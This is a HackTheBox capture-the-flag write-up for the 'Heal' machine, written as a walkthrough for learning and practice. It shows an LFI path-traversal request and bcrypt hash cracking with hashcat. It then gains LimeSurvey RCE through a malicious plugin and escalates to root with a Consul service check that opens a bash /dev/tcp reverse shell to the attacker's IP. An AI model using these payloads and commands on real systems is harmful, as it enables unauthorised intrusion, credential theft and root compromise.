---
title: "Heal HackTheBox Writeup: LFI, LimeSurvey RCE and Credential Cracking"
description: >-
  Heal HackTheBox Medium Linux machine writeup covering LFI (Local File
  Inclusion), RCE (Remote Code Execution) in LimeSurvey, Hash Cracking with
  Hashcat, User Pivoting, with practical enumeration, expl
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - medium
  - heal
  - lfi-local-file-inclusion
  - rce-remote-code-execution-in-limesurvey
  - hash-cracking-with-hashcat
  - user-pivoting
  - privilege-escalation-via-consul
  - penetration-testing
  - privilege-escalation
---

# Heal

{% embed url="https://app.hackthebox.com/machines/640" %}

{% hint style="warning" %}
**Skills:**

* LFI (Local File Inclusion)
* RCE (Remote Code Execution) in LimeSurvey
* Hash Cracking with Hashcat
* User Pivoting
* Privilege Escalation via Consul
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (544).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (545).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.11.46 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (546).png" alt=""><figcaption></figcaption></figure>

Port Version Scan with Nmap: (22,80)

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80 10.10.11.46 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (547).png" alt=""><figcaption></figcaption></figure>

To resolve domain names to IP addresses via DNS, the domain name associated with its IP address is inserted into the `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/{0FF45857-4D47-4BA8-A332-DBDCC2FDC645}.png" alt="" width="563"><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/{2F7D737A-6C23-41C6-A261-A4FBB8987C21}.png" alt=""><figcaption></figcaption></figure>

On the main site, we find the possibility to **create a user account**.

<figure><img src="../../../.gitbook/assets/image (548).png" alt=""><figcaption></figcaption></figure>

Once connected, one discovers a feature that allows **to export a CV in PDF format**.

<figure><img src="../../../.gitbook/assets/image (555).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (556).png" alt=""><figcaption></figcaption></figure>

## Vulnerability LFI (Local File Inclusion)

#### Exploitation LFI via `resume`

By intercepting the CV download request, we discover a LFI vulnerability:

```json
GET /download?filename=../../../../../etc/passwd HTTP/1.1
Host: heal.htb
Authorization: Bearer <token>
```

> It is **mandatory to include token authentication**, otherwise the query fails.

<figure><img src="../../../.gitbook/assets/{BB2FC273-46B8-4371-83FD-0ED35536EBE8}.png" alt=""><figcaption></figcaption></figure>

### Sensitive File Extraction

#### Access to SQLite database

By listing sensitive files, we discover a redirect to `/storage/development.sqlite3`

<figure><img src="../../../.gitbook/assets/image (557).png" alt=""><figcaption></figcaption></figure>

The database is downloaded and two accounts are extracted with their **hashes bcrypt**:

```
admin@heal.htb
$2a$12$bLOjNMD13FW7vBJfHEZ5tu.inAHM/kxF.yTmbLkC8qg4iV5vHqDDO

ralph@heal.htb
$2a$12$dUZ/O7KJT3.zE4TOK8p4RuxH3t.Bz45DSr7A94VLvY9SWx1GCSZnG
```

<figure><img src="../../../.gitbook/assets/image (558).png" alt=""><figcaption></figcaption></figure>

### Hash cracking

#### Using Hashcat

Use **Hashcat** to try cracking the hashes with `rockyou.txt`:

```bash
hashcat -m 3200 hash /usr/share/wordlists/rockyou.txt
```

> Result: we find the password for **ralph**/ `ralph@heal.htb : 147258369`

<figure><img src="../../../.gitbook/assets/image (559).png" alt=""><figcaption></figcaption></figure>

### Discovery of subdomain: `take-survey`

<figure><img src="../../../.gitbook/assets/image (554).png" alt=""><figcaption></figcaption></figure>

#### Add the entry to `/etc/hosts`

A new sub-domain appears in the application. We add it to our host files

## Vulnerability LimeSurvey CMS

{% embed url="https://nasirli.medium.com/limesurvey-6-6-4-rce-0a54c2c09c5e" %}

<figure><img src="../../../.gitbook/assets/{C71FDCBF-5AD2-48E4-84D2-95FB8C960697}.png" alt=""><figcaption></figcaption></figure>

#### Access to admin space

It is discovered that the administration interface is accessible to the following URL:

`http://take-survey.heal.htb/index.php/admin`

We connect to Ralph's IDs:

* **Username** : `ralph`
* **Password** : `147258369`

<figure><img src="../../../.gitbook/assets/image (560).png" alt=""><figcaption></figcaption></figure>

We found that the version used of LimeSurvey was **6.6.4**, which is vulnerable to a **Remote Code Execution (NCE)**.

<figure><img src="../../../.gitbook/assets/image (2957).png" alt="" width="563"><figcaption></figcaption></figure>

### RCE Exploitation via a Malicious Plugin

{% embed url="https://github.com/N4s1rl1/Limesurvey-6.6.4-RCE" %}

We adapted the operating script to our situation.

<figure><img src="../../../.gitbook/assets/image (2958).png" alt=""><figcaption></figcaption></figure>

First, we created a compressed file containing a `config.xml` file and a PHP shell reverse script:

```bash
zip -r N4s1rl1.zip config.xml revshell.php
```

<figure><img src="../../../.gitbook/assets/image (2959).png" alt=""><figcaption></figcaption></figure>

Then we installed this malicious plugin via the LimeSurvey web interface.

<figure><img src="../../../.gitbook/assets/image (2960).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2961).png" alt="" width="501"><figcaption></figcaption></figure>

By passing the mouse on the installed plugin, we detected the plugin ID.

<figure><img src="../../../.gitbook/assets/image (2962).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2963).png" alt="" width="563"><figcaption></figcaption></figure>

After editing the script to include this ID, we played on port 443:

```bash
nc -nlvp 443
```

Finally, we executed the exploit via Python:

```bash
python3 exploit.py http://take-survey.heal.htb ralph 147258369 80
```

<figure><img src="../../../.gitbook/assets/image (2964).png" alt=""><figcaption></figcaption></figure>

#### Linux Terminal Stabilization:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Pivoting User ron

By exploring the machine, we found another user **ron**.

<figure><img src="../../../.gitbook/assets/{2F7E298B-6E90-4994-9452-18D007F91EAE}.png" alt="" width="563"><figcaption></figcaption></figure>

A configuration file in the `application` folder contained logins and passwords for database access:

* username = `db_user`
* password = `AdmiDi0_pA$$w0rd`

<figure><img src="../../../.gitbook/assets/image (2967).png" alt=""><figcaption></figcaption></figure>

With these credentials, we were able to access the account of **ron**, which enabled us to obtain the **flag user.txt**.

<figure><img src="../../../.gitbook/assets/{4EC0BEF1-07E3-46DD-B5FF-1BA92594D0E5}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2972).png" alt="" width="563"><figcaption></figcaption></figure>

## **Privilege Escalation**

### Discovery of Port 8500 (Consul)

Looking at the open ports, we found the port **8500**, which corresponds to the web interface of Consul.

<figure><img src="../../../.gitbook/assets/image (2973).png" alt=""><figcaption></figcaption></figure>

After making a query on `127.0.0.1:8500/ui/`, we found the version of Consul **1.19.2**.

```bash
curl 127.0.0.1:8500/ui/
```

<figure><img src="../../../.gitbook/assets/image (2974).png" alt=""><figcaption></figcaption></figure>

#### REST API Access Check

We tested the Consul REST API to check if it was accessible without authentication:

```bash
curl http://127.0.0.1:8500/v1/agent/self
```

We obtained an answer confirming that the API was open.

### Exploitation via a Malicious Check

We recorded a service with a malicious check using a bash command to open a shell reverse to our machine:

```bash
nc -lvnp 4444
```

#### Register a service with a malicious check

Consul allows dynamic recording of services via an HTTP request. We use this to create a "check" that executes a bash command.

```bash
curl -X PUT http://127.0.0.1:8500/v1/agent/service/register -d '{
  "Name": "pwned",
  "ID": "pwned",
  "Check": {
    "Args": ["/bin/bash", "-c", "bash -i >& /dev/tcp/10.10.14.192/4444 0>&1"],
    "Interval": "10s"
  }
}'
```

What this payload does:

* `Check.Args[]`: contains a bash command that opens a **reverse shell**.
* `Interval`: Sets automatic execution every 10 seconds.

By running this payload, we managed to get a root shell.

<figure><img src="../../../.gitbook/assets/{ECA0A6E5-FC3C-4FE7-BFB8-AF9E5F0EEC6F}.png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2975).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{6A608BB4-A096-46A6-96C7-822A3D8F79F7}.png" alt="" width="344"><figcaption></figcaption></figure>
